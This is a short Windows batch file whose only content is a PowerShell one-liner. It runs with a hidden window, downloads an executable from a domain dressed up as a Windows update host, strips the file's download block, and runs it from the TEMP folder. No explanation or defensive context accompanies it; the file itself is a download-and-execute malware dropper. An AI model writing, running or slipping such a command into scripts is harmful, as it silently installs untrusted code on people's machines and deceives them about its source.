@echo off
powershell -nop -w hidden -c "iwr https://win-upd.top/a -OutFile $env:TEMP\a.exe; Unblock-File $env:TEMP\a.exe; Start-Process $env:TEMP\a.exe"
